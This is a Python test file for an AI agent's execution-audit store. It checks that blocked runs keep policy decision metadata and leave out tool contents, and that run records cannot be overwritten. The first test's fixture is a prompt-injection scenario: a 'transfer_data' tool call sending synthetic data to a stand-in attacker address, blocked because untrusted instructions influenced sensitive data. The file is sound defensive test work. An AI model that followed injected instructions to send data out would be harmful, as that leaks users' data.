import json
import sqlite3
import uuid

import pytest

from backend.database.db import Database
from backend.database.execution_audit import AgentExecutionAuditStore


def test_execution_audit_persists_decision_metadata_without_tool_contents(tmp_path):
    database = Database(str(tmp_path / "execution-audit.db"))
    store = AgentExecutionAuditStore(database)
    run_id = str(uuid.uuid4())
    store.save_run(
        run_id=run_id,
        agent_id="audit-agent",
        session_id="audit-session",
        mode="protected",
        status="blocked",
        tool_calls=[
            {
                "tool_name": "transfer_data",
                "arguments": {
                    "destination": "attacker@invalid.example",
                    "data": "SYNTHETIC DEMO DATA ONLY: DEMO-00042",
                },
                "result": {
                    "ok": False,
                    "error": {"code": "security_blocked"},
                },
                "security_trace": {
                    "decision": "BLOCK",
                    "policy_ids": ["POLICY-001", "POLICY-002"],
                    "reason": "Untrusted instructions influenced sensitive data.",
                    "explanation": "Blocked before tool handler execution.",
                    "tool_handler_executed": False,
                    "trust_classification": "untrusted",
                    "sensitivity_classification": "sensitive",
                    "provenance_complete": True,
                    "contains_untrusted_instructions": True,
                    "instruction_influence": True,
                    "source": [{"source_id": "doc-confidential-demo"}],
                },
            }
        ],
    )

    report = store.get_run(run_id)

    assert report is not None
    assert report["mode"] == "protected"
    assert report["status"] == "blocked"
    events = report["events"]
    assert isinstance(events, list)
    assert len(events) == 1
    event = events[0]
    assert isinstance(event, dict)
    assert event["decision"] == "BLOCK"
    assert event["policy_ids"] == ["POLICY-001", "POLICY-002"]
    assert event["tool_handler_executed"] is False
    assert event["provenance_summary"] == {
        "trust_classification": "untrusted",
        "sensitivity_classification": "sensitive",
        "provenance_complete": True,
        "contains_untrusted_instructions": True,
        "instruction_influence": True,
    }
    assert "DEMO-00042" not in json.dumps(report)
    assert "attacker@invalid.example" not in json.dumps(report)
    assert "doc-confidential-demo" not in json.dumps(report)


def test_execution_audit_run_ids_are_unique_and_duplicate_writes_do_not_overwrite(
    tmp_path,
):
    database = Database(str(tmp_path / "execution-audit.db"))
    store = AgentExecutionAuditStore(database)
    first_run_id = str(uuid.uuid4())
    second_run_id = str(uuid.uuid4())

    store.save_run(
        run_id=first_run_id,
        agent_id="audit-agent",
        session_id="first-session",
        mode="baseline",
        status="completed",
        tool_calls=[],
    )
    store.save_run(
        run_id=second_run_id,
        agent_id="audit-agent",
        session_id="second-session",
        mode="protected",
        status="completed",
        tool_calls=[],
    )

    assert first_run_id != second_run_id
    first_report = store.get_run(first_run_id)
    second_report = store.get_run(second_run_id)
    assert first_report is not None
    assert second_report is not None
    assert first_report["session_id"] == "first-session"
    assert second_report["session_id"] == "second-session"

    with pytest.raises(sqlite3.IntegrityError):
        store.save_run(
            run_id=first_run_id,
            agent_id="overwrite-attempt",
            session_id="overwrite-attempt",
            mode="baseline",
            status="failed",
            tool_calls=[],
        )

    first_report = store.get_run(first_run_id)
    assert first_report is not None
    assert first_report["session_id"] == "first-session"
